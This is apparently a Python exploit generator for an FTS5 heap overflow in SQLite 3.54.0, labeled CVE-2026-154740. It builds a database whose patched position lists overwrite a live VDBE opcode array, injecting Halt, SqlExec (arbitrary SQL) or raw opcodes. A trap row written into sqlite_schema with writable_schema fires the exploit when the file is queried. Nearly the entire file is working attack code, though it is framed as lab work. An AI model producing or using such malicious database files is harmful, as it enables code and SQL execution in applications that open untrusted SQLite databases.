#!/usr/bin/env python3
"""gen_vdbe.py - build a lab DB where the CVE-2026-154740 overflow overwrites a
live Vdbe aOp array (FTS5 internal statement) and injects VDBE instructions.

Chain (lab, SQLite 3.54.0, simulated XZone):
  - FTS5 table `ft`: R=44 rows of the overflow-max family + sentinel row T
    with K=106 tokens 'ab' carrying a 106-byte patched position list.
  - Query smuggled in sqlite_schema: CREATE TABLE IF NOT EXISTS pwn AS
        SELECT count(*) FROM n CROSS JOIN ft('a*')
    (n is a plain 3-row table; CROSS JOIN forces n outer / ft inner, so the
    FTS5 cursor is re-filtered for each row and the internal statement
    "SELECT pgno FROM ft_idx WHERE segid=? AND term<=? ORDER BY term DESC LIMIT 1"
    is re-stepped each time).
  - In fts5SetupPrefixIter, fts5MergePrefixLists allocates `out` (nSpace=1024,
    bin 1024 chunk 17 block b1).  It is freed and the next allocations put the
    live aOp (req 1000) of the ft_idx statement in block b2, right after it.
    The overflow (102 bytes) starts at out+nSpace = aOp+0 and rewrites op0,
    op1 and the first 22 bytes of op2.
  - Because R=44 and K=106, the sentinel copy starts inside the 1024 block
    (out.n=1018 before the copy, blob = [nSz varint 2 bytes][payload 106]);
    overflow bytes = payload[4:106].  The last 10 payload bytes (96..105) are
    also parsed as the end of the merged doclist: they must form one final
    entry ending exactly at nn (delta=1, nSz=0x10/nPos=8, 8 position bytes) or
    FTS5 raises SQLITE_CORRUPT before the second filter.  This forces
    payload[96]=0x01, payload[97]=0x10 (= op2.p3 low bytes).
  - On the 2nd and 3rd xFilter, fts5IdxNextStmt binds + sqlite3_reset + step
    the corrupted statement: pc=0 executes op0 with aMem/apCsr reset.

Modes:
  ctrl     op0=Init(p2=16), op1=Noop(1,3), op2=Integer(1,1)  -> baseline
  halt     op0=Halt(0,0,0)                                    -> controlled stop
  sqlexec  op0=SqlExec(p4=sqlptr, p4type=P4_STATIC)            -> arbitrary SQL
           (p4 points to a known-address string, e.g. xz_fake_leaf in the lab)
  raw      op0 from --raw-hex (40 bytes hex, padded with zeros)

Usage:
  gen_vdbe.py out.db --mode halt [--sqlite /tmp/heap-prim/sqlite3_354]
  gen_vdbe.py out.db --mode sqlexec --sqlptr 0x5353a0
  gen_vdbe.py out.db --mode raw --raw-hex 03414141...
"""
import argparse, os, sqlite3, subprocess, sys

A = 0x7FFFFF00
B = 1
D = A + B
R_DEF = 44
K_DEF = 106

# VdbeOp layout in this build (SQLITE_ENABLE_STMT_SCANSTATUS, no EXPLAIN_COMMENTS):
#   u8 opcode; i8 p4type; u16 p5; int p1; int p2; int p3; u64 p4; u64 nExec; u64 nCycle = 40 bytes
OP_SIZE = 40


def rdvar(b, i):
    v = 0
    n = 0
    while True:
        c = b[i + n]
        n += 1
        if n <= 8:
            v = (v << 7) | (c & 0x7F)
        else:
            v = (v << 8) | c
        if not (c & 0x80) or n >= 9:
            break
    return v, n


def parse_leaf2(b):
    nn = len(b)
    fro = (b[0] << 8) | b[1]
    sz = (b[2] << 8) | b[3]
    i = sz
    offs = []
    cur = 0
    while i < nn:
        v, n = rdvar(b, i)
        i += n
        cur += v
        offs.append(cur)
    terms = []
    prev = b''
    for ti, off in enumerate(offs):
        i = off
        if ti == 0:
            nNew, n = rdvar(b, i); i += n
            term = b[i:i + nNew]; i += nNew
        else:
            nKeep, n = rdvar(b, i); i += n
            nNew, n = rdvar(b, i); i += n
            term = prev[:nKeep] + b[i:i + nNew]; i += nNew
        prev = term
        end = offs[ti + 1] if ti + 1 < len(offs) else sz
        entries = []
        rowid = 0
        while i < end:
            estart = i
            d, n = rdvar(b, i); i += n
            rowid += d
            s, n = rdvar(b, i); i += n
            npos = s >> 1
            nsize = s & 1
            entries.append((estart, rowid, npos, nsize, i, i + npos))
            i += npos
        terms.append((term, entries))
    return fro, sz, offs, terms


def make_db(path, R, K, sqlite_cli, pgsz=65536):
    if os.path.exists(path):
        os.remove(path)
    sql = ["CREATE VIRTUAL TABLE ft USING fts5(c0, content='');",
           "INSERT INTO ft(ft,rank) VALUES('pgsz', %d);" % pgsz,
           "BEGIN;"]
    items = []
    for i in range(1, R + 1):
        s = i * D
        items.append((s, 'aa ab'))
        items.append((s + A, 'aa'))
    T = (R + 1) * D
    items.append((T, ' '.join(['ab'] * K)))
    for rid, txt in sorted(items):
        sql.append("INSERT INTO ft(rowid,c0) VALUES(%d,'%s');" % (rid, txt))
    sql.append("COMMIT;")
    p = subprocess.run([sqlite_cli, path], input="\n".join(sql) + "\n",
                       text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("sqlite3 failed: %s\n%s" % (p.stderr, p.stdout))
    return T


def corrupt_and_patch(path, T, payload):
    con = sqlite3.connect(path)
    rows = list(con.execute("SELECT id, block FROM ft_data WHERE id > 16 ORDER BY id"))
    npatched = 0
    sent = None
    for id_, b in rows:
        b = bytearray(b)
        fro, sz, offs, terms = parse_leaf2(bytes(b))
        for term, entries in terms:
            if term not in (b'0aa', b'0ab'):
                continue
            for (estart, rowid, npos, nsize, poff, pend) in entries:
                if npos == 1:
                    b[poff] = 0x01
                    npatched += 1
                elif rowid == T:
                    sent = (estart, rowid, npos, nsize, poff, pend)
                    if pend - poff != len(payload):
                        sys.exit("sentinel poslist len %d != payload len %d" % (pend - poff, len(payload)))
                    b[poff:pend] = payload
        con.execute("UPDATE ft_data SET block=? WHERE id=?", (bytes(b), id_))
    con.commit()
    con.close()
    if sent is None:
        sys.exit("sentinel entry not found")
    return npatched, sent


def op(opcode, p4type=0, p5=0, p1=0, p2=0, p3=0, p4=0):
    b = bytearray(OP_SIZE)
    b[0] = opcode & 0xFF
    b[1] = p4type & 0xFF
    b[2] = p5 & 0xFF
    b[3] = (p5 >> 8) & 0xFF
    b[4:8] = int(p1).to_bytes(4, 'little', signed=True)
    b[8:12] = int(p2).to_bytes(4, 'little', signed=True)
    b[12:16] = int(p3).to_bytes(4, 'little', signed=True)
    b[16:24] = (int(p4) & ((1 << 64) - 1)).to_bytes(8, 'little')
    return bytes(b)


# Opcodes (SQLite 3.54.0, see sqlite3.c #define OP_*)
OP_INIT = 8
OP_NOOP = 188
OP_INTEGER = 72
OP_HALT = 71
OP_SQLEXEC = 149
P4_STATIC = -1

TAIL = bytes([0x01, 0x10])  # final doclist entry: delta=1, nSz=0x10 -> nPos=8


def build_payload(mode, sqlptr=0, raw_hex=None):
    payload = bytearray(98)  # 0..3 filler, 4..43 op0, 44..83 op1, 84..97 op2[0..13]; tail at 96..105 overlaps op2[12..21]
    # We assemble op0/op1/op2 into an explicit 106-byte buffer instead.
    payload = bytearray(106)
    payload[0] = 0x02
    for i in range(1, 4):
        payload[i] = 0x03
    if mode == 'ctrl':
        p0 = op(OP_INIT, p2=16)
        p1 = op(OP_NOOP, p1=1, p2=3)
    elif mode == 'halt':
        p0 = op(OP_HALT)
        p1 = op(OP_NOOP, p1=1, p2=3)
    elif mode == 'sqlexec':
        p0 = op(OP_SQLEXEC, p4type=P4_STATIC, p4=sqlptr)
        p1 = op(OP_NOOP, p1=1, p2=3)
    elif mode == 'raw':
        raw = bytes.fromhex(raw_hex or '')
        if len(raw) > OP_SIZE:
            sys.exit("--raw-hex must be <= 40 bytes")
        p0 = raw + bytes(OP_SIZE - len(raw))
        p1 = op(OP_NOOP, p1=1, p2=3)
    else:
        sys.exit("unknown mode")
    payload[4:44] = p0
    payload[44:84] = p1
    # op2 bytes 0..15 (payload[84..99]) = opcode,p4type,p5,p1,p2,p3
    # op2 bytes 16..21 (payload[100..105]) = low 6 bytes of p4
    # Tail constraint payload[96..97] = 01 10 => op2.p3 low two bytes = 0x1001.
    # Use OP_Integer p1=1 p2=1 with p3 unused; p4 low 6 = 0.
    p2b = bytearray(op(OP_INTEGER, p1=1, p2=1, p3=0x00001001))
    payload[84:100] = p2b[0:16]
    payload[100:106] = p2b[16:22]

    assert payload[96] == 0x01 and payload[97] == 0x10
    return bytes(payload)


def add_n_and_trap(path, sqlite_cli, nrows=3):
    con = sqlite3.connect(path)
    con.execute("CREATE TABLE n(x)")
    con.executemany("INSERT INTO n VALUES(?)", [(i,) for i in range(nrows)])
    con.commit()
    con.close()
    query = "SELECT count(*) FROM n CROSS JOIN ft('a*')"
    trap = (".dbconfig defensive off\nCREATE VIEW pwn AS SELECT 1 AS z;\n"
            "PRAGMA writable_schema=ON;\n"
            "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,"
            "'CREATE TABLE IF NOT EXISTS pwn AS %s');\n" % query.replace("'", "''"))
    p = subprocess.run([sqlite_cli, path], input=trap, text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("trap failed: %s\n%s" % (p.stderr, p.stdout))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("out")
    ap.add_argument("--mode", choices=["ctrl", "halt", "sqlexec", "raw"], default="halt")
    ap.add_argument("--sqlptr", default="0", help="p4 pointer for sqlexec (hex or dec)")
    ap.add_argument("--raw-hex", default=None)
    ap.add_argument("--sqlite", default="/tmp/heap-prim/sqlite3_354")
    ap.add_argument("--r", type=int, default=R_DEF)
    ap.add_argument("--k", type=int, default=K_DEF)
    ap.add_argument("--nrows", type=int, default=3)
    a = ap.parse_args()
    if a.r != R_DEF or a.k != K_DEF:
        sys.exit("this generator fixes R=44, K=106 (payload/tail layout assumes them)")
    payload = build_payload(a.mode, int(a.sqlptr, 0), a.raw_hex)
    T = make_db(a.out, a.r, a.k, a.sqlite)
    npatched, sent = corrupt_and_patch(a.out, T, payload)
    add_n_and_trap(a.out, a.sqlite, a.nrows)
    print("built %s mode=%s R=%d K=%d patched=%d sentinel=%s payload=%s"
          % (a.out, a.mode, a.r, a.k, npatched, sent, payload[:12].hex() + "..."))


if __name__ == "__main__":
    main()
